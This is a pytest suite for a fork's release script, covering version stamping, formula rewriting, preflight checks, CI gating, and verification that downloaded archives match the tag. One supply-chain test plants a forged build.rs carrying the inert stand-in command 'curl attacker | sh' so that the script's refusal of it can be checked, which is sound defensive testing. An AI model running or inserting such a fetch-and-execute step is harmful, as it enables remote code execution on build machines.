"""Focused tests for the downstream release helper; never touch the network."""

from __future__ import annotations

import ast
import hashlib
import importlib.util
import io
import json
import os
import re
import subprocess
import sys
import tarfile
import types
import urllib.error
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
RELEASE_PY = ROOT / "packaging" / "release.py"


def load_release():
    spec = importlib.util.spec_from_file_location("sudo_secretspec_release", RELEASE_PY)
    assert spec and spec.loader
    module = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


@pytest.fixture
def release():
    return load_release()


@pytest.fixture
def cut(release):
    """The release this checkout is stamped at, so a version bump is inert here."""
    return workspace_release(release)


def completed(argv, stdout="", returncode=0):
    return subprocess.CompletedProcess(argv, returncode, stdout=stdout, stderr="")


def workspace_release(release):
    """The release the checked-in workspace version corresponds to.

    `preflight` reads the real `Cargo.toml`, so the tests have to agree with
    whatever it is stamped at. Deriving it keeps a version bump from breaking
    tests that are not about the version.
    """
    text = (ROOT / "Cargo.toml").read_text(encoding="utf-8")
    match = re.search(r'version = "(\d+\.\d+\.\d+-sudo\.\d+)"', text)
    assert match, "workspace Cargo.toml is not stamped with a downstream version"
    return release.parse_release(match.group(1))


def test_python_manifests_follow_the_downstream_release_stamp(
    tmp_path, monkeypatch, release, cut
):
    spec = importlib.util.spec_from_file_location(
        "stamp", ROOT / "packaging" / "stamp.py"
    )
    assert spec and spec.loader
    stamp = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(stamp)
    for relpath in (*stamp.STAMP_SITES, *stamp.PYTHON_STAMP_SITES):
        dest = tmp_path / relpath
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_bytes((ROOT / relpath).read_bytes())
    monkeypatch.setattr(stamp, "ROOT", tmp_path)
    monkeypatch.setattr(stamp, "load_release_module", lambda: release)
    cargo_calls = []
    monkeypatch.setattr(
        stamp.subprocess,
        "run",
        lambda argv, *, cwd, **kwargs: cargo_calls.append((cwd, argv)),
    )
    for serial in (cut.serial, cut.serial + 1, cut.serial + 1):
        cargo_calls.clear()
        version = f"{release.UPSTREAM_VERSION}-sudo.{serial}"
        assert stamp.main(["--version", version]) == 0
        assert cargo_calls == [
            (tmp_path, ["cargo", "update", "--workspace"]),
            (tmp_path, ["cargo", "update", "--workspace", "--locked"]),
            (tmp_path / "secretspec-peer", ["cargo", "update", "--workspace"]),
            (
                tmp_path / "secretspec-peer",
                ["cargo", "update", "--workspace", "--locked"],
            ),
        ]
        assert f'version = "{version}"' in (tmp_path / "Cargo.toml").read_text()
        for relpath in ("secretspec-py/Cargo.toml", "secretspec-py/pyproject.toml"):
            assert (
                f'version = "{release.UPSTREAM_VERSION}+sudo.{serial}"'
                in (tmp_path / relpath).read_text()
            )


# The git half of a passing preflight; each test supplies its own `gh` response.
PREFLIGHT_GIT_OUTPUTS = {
    ("git", "status", "--porcelain"): "",
    ("git", "branch", "--show-current"): "sudo-main\n",
    (
        "git",
        "remote",
        "get-url",
        "origin",
    ): "https://github.com/frdminc/sudo-secretspec.git\n",
    (
        "git",
        "remote",
        "get-url",
        "upstream",
    ): "https://github.com/cachix/secretspec.git\n",
    ("git", "rev-parse", "v0.21.1^{commit}"): "abc\n",
    ("git", "merge-base", "--is-ancestor", "v0.21.1", "HEAD"): "",
    ("git", "show", "v0.21.1:Cargo.toml"): '[workspace.package]\nversion = "0.21.1"\n',
    ("git", "config", "--get", "user.signingkey"): "~/.ssh/git_signing_key.pub\n",
    ("git", "config", "--get", "gpg.format"): "ssh\n",
    ("git", "config", "--get", "gpg.ssh.allowedSignersFile"): f"{Path(__file__)}\n",
    (
        "gh",
        "api",
        "repos/frdminc/sudo-secretspec/immutable-releases",
    ): json.dumps({"enabled": True, "enforced_by_owner": False}),
}


def test_release_identity_is_derived_from_the_serial(release, cut):
    cut = release.parse_release("0.21.1-sudo.5")
    assert cut.serial == 5
    assert cut.version == "0.21.1-sudo.5"
    assert cut.tag == "v0.21.1-sudo.5"
    assert cut.title == "SecretSpec 0.21.1 — sudo-secretspec downstream 5"
    assert cut.archive_url == (
        "https://github.com/frdminc/sudo-secretspec/archive/refs/tags/"
        "v0.21.1-sudo.5.tar.gz"
    )


def test_only_downstream_versions_on_the_pinned_upstream_base_are_accepted(release):
    # The upstream base stays a constant: rebasing onto a new upstream tag is a
    # separate decision, not something a --version argument may do implicitly.
    for bad in (
        "0.20.0-sudo.1",
        "0.21.1",
        "0.19.1-sudo.1",
        "v0.21.1-sudo.1",
        "0.21.1-sudo.0",
        "0.21.1-sudo.01",
        "0.21.1-other.1",
        # The pre-rename spelling is no longer a version this script may cut.
        # It still has to be *recognized* when restamping a formula, which is
        # ANY_VERSION_RE's job, not parse_release's.
        "0.21.1-djbclark.4",
        "",
    ):
        with pytest.raises(release.ReleaseError):
            release.parse_release(bad)


def test_https_release_url_guard(release):
    release.validate_release_url(
        "https://github.com/frdminc/sudo-secretspec/archive/refs/tags/v0.21.1-sudo.1.tar.gz"
    )
    for url in ("http://github.com/x", "file:///tmp/x", "https://example.com/x"):
        with pytest.raises(release.ReleaseError):
            release.validate_release_url(url)


def test_formula_rewrite_restamps_every_version_site(tmp_path: Path, release, cut):
    # Rewriting only the `url` shipped a formula that fetched the new tarball
    # while declaring and asserting the previous version, so `brew test` failed
    # after the tag and the GitHub Release were already published.
    formula = tmp_path / "sudo-secretspec.rb"
    formula.write_text(
        '  url "https://github.com/frdminc/sudo-secretspec/archive/refs/tags/'
        'v0.19.1-djbclark.1.tar.gz"\n'
        '  version "0.19.1-djbclark.1"\n'
        f'  sha256 "{"0" * 64}"\n'
        "  test do\n"
        '    assert_match "0.19.1-djbclark.1", shell_output("secretspec --version")\n'
        '    assert_match "sudo-secretspec 0.19.1-djbclark.1", shell_output("x")\n'
        "  end\n",
        encoding="utf-8",
    )
    cut = release.parse_release("0.21.1-sudo.5")

    release.rewrite_formula(formula, cut, "a" * 64)

    text = formula.read_text(encoding="utf-8")
    # The fixture is deliberately on the pre-rename spelling: a formula carried
    # across the djbclark -> sudo rename must be restamped, not left behind.
    assert "0.19.1-djbclark.1" not in text, text
    assert text.count("0.21.1-sudo.5") == release.FORMULA_VERSION_SITES
    assert f'url "{cut.archive_url}"' in text
    assert f'sha256 "{"a" * 64}"' in text


def test_formula_rewrite_refuses_an_unexpected_number_of_version_sites(
    tmp_path: Path, release
):
    formula = tmp_path / "sudo-secretspec.rb"
    formula.write_text(
        '  url "https://github.com/frdminc/sudo-secretspec/archive/refs/tags/'
        'v0.19.1-djbclark.1.tar.gz"\n'
        f'  sha256 "{"0" * 64}"\n',
        encoding="utf-8",
    )
    with pytest.raises(release.ReleaseError, match="version references"):
        release.rewrite_formula(
            formula, release.parse_release("0.21.1-sudo.5"), "a" * 64
        )


def test_the_real_formula_has_exactly_the_expected_version_sites(release):
    """The count `rewrite_formula` enforces must match the shipped formula.

    This is the regression test for the bug above: the explicit `version`
    stanza and the two `brew test` assertions were added to the formula long
    after the rewriter was written, and nothing tied the two together.
    """
    text = release.FORMULA.read_text(encoding="utf-8")
    assert len(release.ANY_VERSION_RE.findall(text)) == release.FORMULA_VERSION_SITES, (
        text
    )


def test_preflight_validates_branch_remotes_lineage_and_fork(monkeypatch, release):
    calls = []

    def fake_run(argv, **kwargs):
        calls.append(argv)
        key = tuple(argv)
        outputs = {
            **PREFLIGHT_GIT_OUTPUTS,
            (
                "gh",
                "repo",
                "view",
                "frdminc/sudo-secretspec",
                "--json",
                "nameWithOwner,parent,defaultBranchRef",
            ): json.dumps(
                {
                    "nameWithOwner": "frdminc/sudo-secretspec",
                    "parent": {"nameWithOwner": "cachix/secretspec"},
                    "defaultBranchRef": {"name": "sudo-main"},
                }
            ),
        }
        return completed(argv, outputs.get(key, ""))

    monkeypatch.setattr(release, "run", fake_run)
    release.preflight(workspace_release(release), allow_dirty=False)
    assert ["git", "merge-base", "--is-ancestor", "v0.21.1", "HEAD"] in calls


def test_preflight_refuses_a_serial_that_is_already_published(monkeypatch, release):
    """Catch a re-used serial before the tests run and a local tag exists.

    The remote is the authority, not the local tag list: a serial can have been
    published from another checkout entirely.
    """

    def fake_run(argv, **kwargs):
        if argv[:2] == ["git", "ls-remote"]:
            return completed(argv, "9f4c…\trefs/tags/v0.21.1-sudo.9\n")
        if argv[:4] == ["gh", "repo", "view", "frdminc/sudo-secretspec"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": "frdminc/sudo-secretspec",
                        "parent": {"nameWithOwner": "cachix/secretspec"},
                        "defaultBranchRef": {"name": "sudo-main"},
                    }
                ),
            )
        return completed(argv, PREFLIGHT_GIT_OUTPUTS.get(tuple(argv), ""))

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match="already published"):
        release.preflight(workspace_release(release), allow_dirty=False)


def test_preflight_refuses_a_workspace_stamped_at_another_version(monkeypatch, release):
    def fake_run(argv, **kwargs):
        if argv[:4] == ["gh", "repo", "view", "frdminc/sudo-secretspec"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": "frdminc/sudo-secretspec",
                        "parent": {"nameWithOwner": "cachix/secretspec"},
                        "defaultBranchRef": {"name": "sudo-main"},
                    }
                ),
            )
        return completed(argv, PREFLIGHT_GIT_OUTPUTS.get(tuple(argv), ""))

    monkeypatch.setattr(release, "run", fake_run)
    # A serial nobody will ever cut, so it cannot match the real Cargo.toml.
    with pytest.raises(release.ReleaseError, match="bump Cargo.toml"):
        release.preflight(release.parse_release("0.21.1-sudo.999"), allow_dirty=False)


@pytest.mark.parametrize("workspace", [Path("."), Path("secretspec-peer")])
def test_preflight_refuses_a_lockfile_that_disagrees_with_the_manifest(
    monkeypatch, release, workspace
):
    """The guard that v0.19.1-sudo.4 shipped without.

    That release bumped Cargo.toml and left Cargo.lock naming the previous
    version. The formula builds with `cargo install --locked`, so the published
    tag aborted before compiling anything. Check each workspace before a tag
    exists, using a command that can validate the lock without downloading
    package sources.
    """

    def fake_run(argv, **kwargs):
        if argv[:2] == ["cargo", "update"]:
            assert argv == ["cargo", "update", "--workspace", "--locked"]
            assert kwargs.get("check") is False, "must not raise past the guard"
            return completed(
                argv, returncode=101 if kwargs["cwd"] == ROOT / workspace else 0
            )
        if argv[:4] == ["gh", "repo", "view", "frdminc/sudo-secretspec"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": "frdminc/sudo-secretspec",
                        "parent": {"nameWithOwner": "cachix/secretspec"},
                        "defaultBranchRef": {"name": "sudo-main"},
                    }
                ),
            )
        return completed(argv, PREFLIGHT_GIT_OUTPUTS.get(tuple(argv), ""))

    monkeypatch.setattr(release, "run", fake_run)
    lockfile = re.escape(str(workspace / "Cargo.lock"))
    with pytest.raises(release.ReleaseError, match=f"{lockfile} is out of date"):
        release.preflight(workspace_release(release), allow_dirty=False)


def test_any_version_re_matches_both_downstream_spellings(release):
    """Restamping must recognize the pre-rename spelling as well as the current
    one, or a formula carried across the rename keeps its stale version."""
    assert release.ANY_VERSION_RE.findall(
        'url ".../v0.19.1-djbclark.3.tar.gz"\nversion "0.19.1-sudo.4"\n'
    ) == ["0.19.1-djbclark.3", "0.19.1-sudo.4"]


def test_parent_slug_accepts_every_gh_parent_shape(release):
    # gh 2.97 omits nameWithOwner inside parent and returns its parts instead.
    assert (
        release.parent_slug(
            {
                "parent": {
                    "id": "R_x",
                    "name": "secretspec",
                    "owner": {"login": "cachix"},
                }
            }
        )
        == "cachix/secretspec"
    )
    # Older/other versions supply the composed slug directly.
    assert (
        release.parent_slug({"parent": {"nameWithOwner": "cachix/secretspec"}})
        == "cachix/secretspec"
    )
    for repo in ({"parent": None}, {}, {"parent": {}}, {"parent": {"name": "x"}}):
        assert release.parent_slug(repo) is None


def test_preflight_accepts_gh_parent_without_name_with_owner(monkeypatch, release):
    def fake_run(argv, **kwargs):
        if argv[:4] == ["gh", "repo", "view", "frdminc/sudo-secretspec"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": "frdminc/sudo-secretspec",
                        "parent": {
                            "id": "R_kgDOPHAtAA",
                            "name": "secretspec",
                            "owner": {"login": "cachix"},
                        },
                        "defaultBranchRef": {"name": "sudo-main"},
                    }
                ),
            )
        return completed(argv, PREFLIGHT_GIT_OUTPUTS.get(tuple(argv), ""))

    monkeypatch.setattr(release, "run", fake_run)
    release.preflight(workspace_release(release), allow_dirty=False)


def test_preflight_rejects_wrong_fork_parent(monkeypatch, release):
    def fake_run(argv, **kwargs):
        if argv[:4] == ["gh", "repo", "view", "frdminc/sudo-secretspec"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": "frdminc/sudo-secretspec",
                        "parent": None,
                        "defaultBranchRef": {"name": "sudo-main"},
                    }
                ),
            )
        outputs = {
            ("git", "status", "--porcelain"): "",
            ("git", "branch", "--show-current"): "sudo-main\n",
            (
                "git",
                "remote",
                "get-url",
                "origin",
            ): "https://github.com/frdminc/sudo-secretspec.git\n",
            (
                "git",
                "remote",
                "get-url",
                "upstream",
            ): "https://github.com/cachix/secretspec.git\n",
            ("git", "rev-parse", "v0.21.1^{commit}"): "abc\n",
            ("git", "merge-base", "--is-ancestor", "v0.21.1", "HEAD"): "",
            (
                "git",
                "show",
                "v0.21.1:Cargo.toml",
            ): '[workspace.package]\nversion = "0.21.1"\n',
        }
        return completed(argv, outputs.get(tuple(argv), ""))

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match="parent"):
        release.preflight(workspace_release(release), allow_dirty=False)


def test_dry_run_lists_remote_actions_without_running(
    monkeypatch, release, capsys, cut
):
    monkeypatch.setattr(release, "preflight", lambda _release, **kwargs: None)
    monkeypatch.setattr(release, "run_tests", lambda **kwargs: None)
    assert release.main(["--version", cut.version, "--dry-run", "--skip-tests"]) == 0
    output = capsys.readouterr().out
    assert f"git tag -s {cut.tag}" in output
    assert f"git verify-tag {cut.tag}" in output
    assert f"git push origin {cut.tag}" in output
    assert "gh release create" in output
    assert "--draft" in output
    assert "--verify-tag" in output
    assert f"gh release edit {cut.tag}" in output
    assert "--draft=false" in output
    assert "Formula/sudo-secretspec.rb" in output


def test_dry_run_still_validates_preflight(monkeypatch, release, cut):
    seen = []
    monkeypatch.setattr(
        release, "preflight", lambda _release, **kwargs: seen.append(kwargs) or None
    )
    monkeypatch.setattr(release, "run", lambda argv, **kwargs: completed(argv))
    assert release.main(["--version", cut.version, "--dry-run", "--skip-tests"]) == 0
    assert seen == [{"allow_dirty": False}]


def test_dry_run_aborts_when_preflight_fails(monkeypatch, release, cut):
    def boom(_release, **kwargs):
        raise release.ReleaseError("fork parent must be cachix/secretspec, got None")

    monkeypatch.setattr(release, "preflight", boom)
    with pytest.raises(release.ReleaseError, match="fork parent"):
        release.main(["--version", cut.version, "--dry-run", "--skip-tests"])


def test_verify_readback_accepts_gh_parent_without_name_with_owner(
    monkeypatch, release, cut
):
    tag_sha = "a" * 40
    commit_sha = "b" * 40

    def fake_run(argv, **kwargs):
        if argv == ["git", "cat-file", "-t", f"refs/tags/{cut.tag}"]:
            return completed(argv, "tag\n")
        if argv == ["git", "rev-parse", f"refs/tags/{cut.tag}"]:
            return completed(argv, f"{tag_sha}\n")
        if argv == ["git", "rev-parse", f"refs/tags/{cut.tag}^{{commit}}"]:
            return completed(argv, f"{commit_sha}\n")
        if argv == ["git", "cat-file", "-p", f"refs/tags/{cut.tag}"]:
            return completed(
                argv, f"object {commit_sha}\n-----BEGIN SSH SIGNATURE-----\n"
            )
        if argv[:3] == ["gh", "repo", "view"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": release.FORK_REPO,
                        "parent": {"name": "secretspec", "owner": {"login": "cachix"}},
                    }
                ),
            )
        if argv[:3] == ["gh", "release", "view"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "tagName": cut.tag,
                        "name": cut.title,
                        "isDraft": False,
                        "isImmutable": True,
                    }
                ),
            )
        if argv[:3] == [
            "gh",
            "api",
            f"repos/{release.FORK_REPO}/git/ref/tags/{cut.tag}",
        ]:
            return completed(
                argv,
                json.dumps(
                    {
                        "ref": f"refs/tags/{cut.tag}",
                        "object": {"type": "tag", "sha": tag_sha},
                    }
                ),
            )
        if argv[:3] == ["gh", "api", f"repos/{release.FORK_REPO}/git/tags/{tag_sha}"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "sha": tag_sha,
                        "tag": cut.tag,
                        "object": {"type": "commit", "sha": commit_sha},
                        "verification": {
                            "verified": True,
                            "reason": "valid",
                            "signature": "-----BEGIN SSH SIGNATURE-----\n...",
                        },
                    }
                ),
            )
        if argv[-1:] == ["--version"]:
            return completed(argv, f"secretspec {cut.version}\n")
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    release.verify_readback(cut, "/opt/homebrew/opt/sudo-secretspec")


def test_verify_readback_checks_repo_tag_release_and_installed_version(
    monkeypatch, release, cut
):
    calls = []
    tag_sha = "a" * 40
    commit_sha = "b" * 40

    def fake_run(argv, **kwargs):
        calls.append(argv)
        if argv == ["git", "cat-file", "-t", f"refs/tags/{cut.tag}"]:
            return completed(argv, "tag\n")
        if argv == ["git", "rev-parse", f"refs/tags/{cut.tag}"]:
            return completed(argv, f"{tag_sha}\n")
        if argv == ["git", "rev-parse", f"refs/tags/{cut.tag}^{{commit}}"]:
            return completed(argv, f"{commit_sha}\n")
        if argv == ["git", "cat-file", "-p", f"refs/tags/{cut.tag}"]:
            return completed(
                argv, f"object {commit_sha}\n-----BEGIN SSH SIGNATURE-----\n"
            )
        if argv[:3] == ["gh", "repo", "view"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": release.FORK_REPO,
                        "parent": {"nameWithOwner": release.UPSTREAM_REPO},
                    }
                ),
            )
        if argv[:3] == ["gh", "release", "view"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "tagName": cut.tag,
                        "name": cut.title,
                        "isDraft": False,
                        "isImmutable": True,
                    }
                ),
            )
        if argv[:3] == [
            "gh",
            "api",
            f"repos/{release.FORK_REPO}/git/ref/tags/{cut.tag}",
        ]:
            return completed(
                argv,
                json.dumps(
                    {
                        "ref": f"refs/tags/{cut.tag}",
                        "object": {"type": "tag", "sha": tag_sha},
                    }
                ),
            )
        if argv[:3] == ["gh", "api", f"repos/{release.FORK_REPO}/git/tags/{tag_sha}"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "sha": tag_sha,
                        "tag": cut.tag,
                        "object": {"type": "commit", "sha": commit_sha},
                        "verification": {
                            "verified": True,
                            "reason": "valid",
                            "signature": "-----BEGIN SSH SIGNATURE-----\n...",
                        },
                    }
                ),
            )
        if argv[-1:] == ["--version"]:
            return completed(argv, f"secretspec {cut.version}\n")
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    release.verify_readback(cut, "/opt/homebrew/opt/sudo-secretspec")
    assert any(argv[:3] == ["gh", "release", "view"] for argv in calls)
    assert any(
        argv[:3] == ["gh", "api", f"repos/{release.FORK_REPO}/git/tags/{tag_sha}"]
        for argv in calls
    )
    assert any(argv[-1:] == ["--version"] for argv in calls)


def test_interruption_cleanup_removes_only_created_tag_and_formula_change(
    monkeypatch, release, cut
):
    calls = []
    monkeypatch.setattr(
        release, "run", lambda argv, **kwargs: calls.append(argv) or completed(argv)
    )
    state = release.CleanupState(
        tag_created=True, tag_pushed=False, formula_changed=True
    )
    release.cleanup_interrupted(cut, state)
    assert calls == [
        ["git", "tag", "-d", cut.tag],
        [
            "git",
            "restore",
            "--staged",
            "--worktree",
            "--",
            "packaging/homebrew/sudo-secretspec.rb",
        ],
    ]


def test_interruption_cleanup_never_deletes_pushed_tag(monkeypatch, release, cut):
    calls = []
    monkeypatch.setattr(
        release, "run", lambda argv, **kwargs: calls.append(argv) or completed(argv)
    )
    release.cleanup_interrupted(
        cut,
        release.CleanupState(tag_created=True, tag_pushed=True, formula_changed=False),
    )
    assert calls == []


class FakeResponse:
    """Minimal stand-in for the object `urlopen` returns as a context manager."""

    def __init__(
        self, payload: bytes, headers: dict | None = None, length: int | None = None
    ):
        self._payload = payload
        # Real responses always carry one; an empty mapping means "undeclared",
        # which is the branch that skips the short-body check.
        self.headers = headers or {}
        # `http.client` sets this only when it parsed the header itself.
        self.length = length

    def __enter__(self):
        return self

    def __exit__(self, *_exc):
        return False

    def read(self, _size):
        payload, self._payload = self._payload, b""
        return payload


def test_the_archive_fetch_survives_a_tarball_that_is_not_ready_yet(
    monkeypatch, release, cut
):
    # GitHub builds the source tarball on first request, and this fetch happens
    # after the tag and Release are published. Giving up on the first 404 sends
    # the operator down the by-hand resume path for a wait.
    import hashlib

    attempts = []
    slept = []

    def flaky(_request, timeout=None):
        attempts.append(timeout)
        if len(attempts) < 3:
            raise release.urllib.error.URLError("not found")
        return FakeResponse(b"tarball")

    monkeypatch.setattr(release._OPENER, "open", flaky)
    monkeypatch.setattr(release.time, "sleep", slept.append)

    assert (
        release.archive_sha256(cut, dry_run=False)
        == hashlib.sha256(b"tarball").hexdigest()
    )
    assert len(attempts) == 3
    # Backoff doubles rather than hammering a tag that is still being packed.
    assert slept == [
        release.ARCHIVE_BACKOFF_SECONDS,
        release.ARCHIVE_BACKOFF_SECONDS * 2,
    ]


def test_a_tarball_that_never_appears_names_the_by_hand_resume_path(
    monkeypatch, release, cut
):
    monkeypatch.setattr(
        release._OPENER,
        "open",
        lambda *_a, **_k: (_ for _ in ()).throw(release.urllib.error.URLError("gone")),
    )
    monkeypatch.setattr(release.time, "sleep", lambda _s: None)

    with pytest.raises(release.ReleaseError) as caught:
        release.archive_sha256(cut, dry_run=False)
    # The tag is already public at this point, so the message has to say so.
    assert "do not re-run" in str(caught.value)


def test_a_partial_download_does_not_poison_the_retry(monkeypatch, release, cut):
    # The hasher is rebuilt per attempt; a stream that dies mid-body has already
    # fed bytes to it, and reusing it would return a digest of retry + retry.
    import hashlib

    class HalfThenFail(FakeResponse):
        """Delivers a chunk, then dies -- the case that poisons a shared hasher."""

        def __init__(self):
            super().__init__(b"")
            self._served = False

        def read(self, _size):
            if not self._served:
                self._served = True
                return b"partial-"
            raise OSError("connection reset")

    responses = [HalfThenFail(), FakeResponse(b"tarball")]
    monkeypatch.setattr(release._OPENER, "open", lambda *_a, **_k: responses.pop(0))
    monkeypatch.setattr(release.time, "sleep", lambda _s: None)

    assert (
        release.archive_sha256(cut, dry_run=False)
        == hashlib.sha256(b"tarball").hexdigest()
    )


def test_a_failed_command_reports_what_it_printed(release):
    # Every command runs captured, so `str(error)` alone gives the exit status
    # and no reason -- which is what the operator sees when a release dies.
    error = subprocess.CalledProcessError(
        1, ["git", "push", "origin", "HEAD"], output="", stderr="remote: rejected\n"
    )
    described = release.describe(error)
    assert "git push origin HEAD" in described
    assert "remote: rejected" in described
    assert "exit 1" in described


def test_a_failed_command_with_only_stdout_still_explains_itself(release):
    error = subprocess.CalledProcessError(
        2, ["brew", "test", "x"], output="Error: no such keg\n", stderr=""
    )
    assert "no such keg" in release.describe(error)


OVERLAY = "a" * 40
TARGET = "b" * 40
CI_BRANCH = "ci/run/HEAD-bbbbbbbb"
PUSHED = (
    f"overlay {OVERLAY} for {TARGET} -> origin {CI_BRANCH}\n"
    f"pushed https://github.com/frdminc/sudo-secretspec/tree/{CI_BRANCH}\n"
)


def mock_poll_clock(monkeypatch, release):
    """Advance recovery deadlines by the requested sleep without waiting in real time."""
    elapsed = 0.0

    def advance(seconds):
        nonlocal elapsed
        elapsed += seconds

    monkeypatch.setattr(
        release, "time", types.SimpleNamespace(sleep=advance, monotonic=lambda: elapsed)
    )


def fake_ci(monkeypatch, release, *, runs, watch_rc=0, refs=None):
    """Script `github-ci-run`, `gh run list` (one reply per lookup) and `gh run watch`.

    `refs` maps a ref to what `git rev-parse` prints; a local ci/base is absent
    unless given.
    """
    calls = []
    replies = list(runs)
    refs = refs or {}

    def fake_run(argv, **kwargs):
        calls.append(argv)
        if argv[:2] == ["git", "rev-parse"]:
            ref = argv[-1]
            return completed(argv, refs.get(ref, ""), 0 if ref in refs else 1)
        if argv[0] == str(release.CI_WRAPPER):
            return completed(argv, PUSHED)
        if argv[:3] == ["gh", "run", "list"]:
            return completed(argv, json.dumps(replies.pop(0)))
        if argv[:3] == ["gh", "run", "watch"]:
            return completed(argv, returncode=watch_rc)
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    mock_poll_clock(monkeypatch, release)
    return calls


def test_ci_gate_watches_the_run_for_its_own_overlay_commit(
    monkeypatch, release, capsys
):
    # The first lookup sees only an older run on the branch (a force-push reuses
    # the name); the gate must wait for the run of the overlay it just pushed.
    calls = fake_ci(
        monkeypatch,
        release,
        runs=[
            [{"databaseId": 1, "headSha": "c" * 40}],
            [{"databaseId": 7, "headSha": OVERLAY}],
        ],
    )
    release.ci_gate(dry_run=False)
    assert calls[0] == ["git", "fetch", "origin", "ci/base"]
    assert calls[2] == [str(release.CI_WRAPPER), "--no-wait", "HEAD"]
    assert ["gh", "run", "list", "-R", release.FORK_REPO, "--branch", CI_BRANCH] == (
        calls[3][:7]
    )
    assert calls[-1][:4] == ["gh", "run", "watch", "7"]
    assert "--exit-status" in calls[-1]
    assert "https://github.com/frdminc/sudo-secretspec/actions/runs/7" in (
        capsys.readouterr().out
    )


def test_ci_gate_refuses_a_red_run_and_names_it(monkeypatch, release):
    fake_ci(
        monkeypatch, release, runs=[[{"databaseId": 9, "headSha": OVERLAY}]], watch_rc=1
    )
    with pytest.raises(release.ReleaseError, match="actions/runs/9"):
        release.ci_gate(dry_run=False)


def _brew_info(linked_keg):
    return json.dumps({"formulae": [{"linked_keg": linked_keg}]})


# What GitHub's generated archive looks like: one prefixed directory of
# ordinary files, plus the commit id in the global pax header. Verified
# against the real v0.19.1-sudo.28 archive (749 members, one top-level entry
# `sudo-secretspec-0.19.1-sudo.28`, pax comment c31befc3...).
_ARCHIVE_FILES = {"README.md": b"readme\n", "src/main.rs": b"fn main() {}\n"}


def _tag_archive(path, commit, *, prefix=None, files=None, release=None):
    """A gzipped tar shaped like GitHub's generated archive for a tag."""
    headers = {"comment": commit} if commit else {}
    if prefix is None:
        prefix = "sudo-secretspec-0.0.0" if release is None else release.archive_prefix
    files = _ARCHIVE_FILES if files is None else files
    with tarfile.open(
        path, "w:gz", format=tarfile.PAX_FORMAT, pax_headers=headers
    ) as tf:
        for name, body in files.items():
            member = tarfile.TarInfo(f"{prefix}/{name}")
            member.size = len(body)
            tf.addfile(member, io.BytesIO(body))
    return path


def _tree_of(files=None):
    """The fingerprint `tree_entries` produces for `files`, without extracting."""
    files = _ARCHIVE_FILES if files is None else files
    entries = {}
    for name, body in files.items():
        entries[name] = ("100644", hashlib.sha256(body).hexdigest())
        # Intermediate directories are entries too, with no mode or digest of
        # their own -- `tree_entries` records only files and symlinks, so a
        # directory never appears. Nothing to add here; this comment is the
        # reason the dict looks flat.
    return entries


def test_archive_commit_reads_the_commit_github_embeds(release, tmp_path):
    """Verified against the real v0.19.1-sudo.28 archive, whose pax comment is
    c31befc3cb35bae1bb9431a58517dfb6ae6e04f4 -- the same value `git rev-parse`
    gives for the tag, and the same one the attestation used as --source-digest.
    """
    commit = "c" * 40
    assert release.archive_commit(_tag_archive(tmp_path / "a.tar.gz", commit)) == commit
    assert release.archive_commit(_tag_archive(tmp_path / "b.tar.gz", None)) is None
    (tmp_path / "junk.tar.gz").write_bytes(b"not a gzip stream")
    assert release.archive_commit(tmp_path / "junk.tar.gz") is None


class _ByteResponse(io.BytesIO):
    """An opener stand-in: a context manager over a fixed body."""

    def __init__(
        self, body: bytes, headers: dict | None = None, length: int | None = 0
    ):
        super().__init__(body)
        self.headers = (
            {"Content-Length": str(len(body))} if headers is None else headers
        )
        # `http.client` counts this down as the body is read, and leaves it
        # None whenever it did not parse a Content-Length of its own -- which
        # is the gate `archive_facts` reads.
        self.length = length

    def __enter__(self):
        return self

    def __exit__(self, *_a):
        return False


def _fake_archive_download(monkeypatch, release, body: bytes):
    monkeypatch.setattr(release._OPENER, "open", lambda *_a, **_k: _ByteResponse(body))


def _stub_tag_tree(monkeypatch, release, files=None):
    """`tag_tree` shells out to `git archive`; tests supply its answer."""
    monkeypatch.setattr(release, "tag_tree", lambda _r: _tree_of(files))


def test_a_forged_archive_with_the_genuine_commit_id_is_refused(
    monkeypatch, release, cut, tmp_path
):
    """1b: the pax comment is data *inside* the archive, so whoever produces
    the bytes chooses it. The reviewer proved a 25-line script could build an
    archive carrying a hostile build.rs and the real commit id, and it passed
    the commit check unchanged (adversary 1b, 2026-10-20). The tree comparison
    is what a forgery cannot pass.
    """
    commit = "a" * 40
    monkeypatch.setattr(release, "output", lambda *_a, **_k: commit)
    _stub_tag_tree(monkeypatch, release)

    forged = dict(_ARCHIVE_FILES)
    forged["build.rs"] = b"fn main() { /* curl attacker | sh */ }"
    body = _tag_archive(
        tmp_path / "forged.tar.gz", commit, release=cut, files=forged
    ).read_bytes()
    _fake_archive_download(monkeypatch, release, body)

    # It carries the genuine commit, so the accident check is satisfied.
    assert release.archive_commit(tmp_path / "forged.tar.gz") == commit
    with pytest.raises(release.ReleaseError) as caught:
        release.require_archive_matches_tag(cut, dry_run=False)
    message = str(caught.value)
    assert f"is not {cut.tag}'s tree" in message
    # The message has to name the file, because this failure lands after the
    # tag is published and the operator is deciding resume-by-hand vs breach.
    assert "build.rs" in message
    assert release.RESUME_BY_HAND_HINT in message


def test_a_changed_file_and_a_missing_file_are_both_caught(
    monkeypatch, release, cut, tmp_path
):
    """Content and absence, not just extra paths: `git archive` of the tag is
    the authority on all three."""
    commit = "a" * 40
    monkeypatch.setattr(release, "output", lambda *_a, **_k: commit)
    _stub_tag_tree(monkeypatch, release)

